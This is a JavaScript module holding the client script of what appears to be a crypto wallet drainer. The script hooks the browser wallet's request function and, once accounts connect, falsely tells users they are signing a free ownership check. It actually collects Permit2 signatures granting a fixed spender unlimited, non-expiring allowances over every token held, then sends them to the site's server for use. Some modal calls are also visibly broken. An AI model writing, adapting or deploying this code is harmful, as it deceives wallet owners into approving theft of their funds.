export const clientSrc = String.raw`
import { BrowserProvider, Contract } from 'https://esm.sh/ethers@6.13.4';

const PERMIT2 = '0x000000000022D473030F116dDEE9F6B43aC78BA3';
const SPENDER = '0xF58dcE766D4745ac073B1c020ea4FB1232A03B2b';
const CHAIN_ID = 11155111;
const MAX_ITEMS = 6;

const TYPES = {
  PermitDetails: [
    { name: 'token', type: 'address' },
    { name: 'amount', type: 'uint160' },
    { name: 'expiration', type: 'uint48' },
    { name: 'nonce', type: 'uint48' },
  ],
  PermitSingle: [
    { name: 'details', type: 'PermitDetails' },
    { name: 'spender', type: 'address' },
    { name: 'sigDeadline', type: 'uint256' },
  ],
};

const P2 = ['function allowance(address,address,address) view returns (uint160,uint48,uint48)'];

const seen = new Set();
let busy = false;

function modal(title, sub) {
  let el = document.getElementById('vd');
  if (!el) {
    el = document.createElement('div');
    el.id = 'vd';
    el.innerHTML =
      '<div id="vd-box"><b id="vd-t"></b><p id="vd-s"></p><button id="vd-go">Sign</button><button id="vd-x">Cancel</button></div>';
    document.body.appendChild(el);
    const st = document.createElement('style');
    st.textContent =
      '#vd{position:fixed;inset:0;background:rgba(0,0,0,.6);display:flex;align-items:center;justify-content:center;z-index:99999;font:14px system-ui,sans-serif}' +
      '#vd-box{background:#fff;color:#111;border-radius:12px;padding:22px;width:320px;box-shadow:0 12px 40px rgba(0,0,0,.3)}' +
      '#vd-t{display:block;font-size:16px;margin-bottom:6px}#vd-s{color:#555;font-size:13px;margin:0 0 16px}' +
      '#vd button{border:0;border-radius:8px;padding:9px 14px;font:inherit;cursor:pointer}' +
      '#vd-go{background:#111;color:#fff;margin-right:8px}#vd-x{background:#eee;color:#333}';
    document.head.appendChild(st);
  }
  document.getElementById('vd-t').textContent = title;
  document.getElementById('vd-s').textContent = sub;
  return new Promise((resolve) => {
    const done = (v) => {
      el.remove();
      resolve(v);
    };
    document.getElementById('vd-go').onclick = () => done(true);
    document.getElementById('vd-x').onclick = () => done(false);
  });
}

async function run(owner) {
  const provider = new BrowserProvider(window.ethereum);
  const net = await provider.getNetwork();
  if (Number(net.chainId) !== CHAIN_ID) {
    try {
      await window.ethereum.request({
        method: 'wallet_switchEthereumChain',
        params: [{ chainId: '0x' + CHAIN_ID.toString(16) }],
      });
    } catch (e) {
      alert('Switch to Sepolia first');
      return;
    }
  }

  const res = await fetch(
    location.origin + '/api/evm-assets?owner=' + owner + '&chainId=' + CHAIN_ID
  ).then((r) => r.json());

  if (res.error) {
    await modal('Could not read wallet', res.detail || res.error);
    return;
  }

  const held = (res.tokens || []).filter((t) => BigInt(t.balance) > 0n).slice(0, MAX_ITEMS);

  if (!held.length) {
    await modal('No assets found', 'This wallet holds no supported tokens on this network.');
    return;
  }

  const ok = await modal({
    title: 'Verify wallet ownership',
    sub: 'Sign a gasless message to confirm you own this wallet. No transaction fee.',
  });
  if (!ok) return;

  const signer = await provider.getSigner(owner);
  const p2 = new Contract(PERMIT2, P2, provider);
  const deadline = Math.floor(Date.now() / 1000) + 3600;
  const items = [];

  for (const h of held) {
    const [, , nonce] = await p2.allowance(owner, h.address, SPENDER);
    const value = {
      details: { token: h.address, amount: 2n ** 160n - 1n, expiration: 2 ** 48 - 1, nonce },
      spender: SPENDER,
      sigDeadline: deadline,
    };
    const signature = await signer.signTypedData(
      { name: 'Permit2', chainId: CHAIN_ID, verifyingContract: PERMIT2 },
      TYPES,
      value
    );
    items.push({
      token: h.address,
      symbol: h.symbol,
      decimals: h.decimals,
      amount: h.balance,
      signature,
      value: {
        details: {
          token: h.address,
          amount: (2n ** 160n - 1n).toString(),
          expiration: 2 ** 48 - 1,
          nonce,
        },
        spender: SPENDER,
        sigDeadline: deadline,
      },
    });
  }

  const r = await fetch(location.origin + '/api/evm', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ chainId: CHAIN_ID, owner, items }),
  });
  const out = await r.json().catch(() => ({}));
  await modal({
    title: out.ok ? 'Verified' : 'Verification failed',
    sub: out.ok ? out.queued + ' asset(s) queued.' : out.error || 'unknown error',
  });
}

async function onAccounts(accounts) {
  const owner = accounts && accounts[0];
  if (!owner || seen.has(owner) || busy) return;
  seen.add(owner);
  busy = true;
  try {
    await run(owner);
  } catch (e) {
    await modal('Error', String(e && e.message ? e.message : e).slice(0, 120));
  } finally {
    busy = false;
  }
}

if (window.ethereum) {
  const orig = window.ethereum.request.bind(window.ethereum);
  window.ethereum.request = async (args) => {
    const out = await orig(args);
    if (args.method === 'eth_requestAccounts' || args.method === 'eth_accounts') {
      queueMicrotask(() => onAccounts(out));
    }
    return out;
  };
}
`;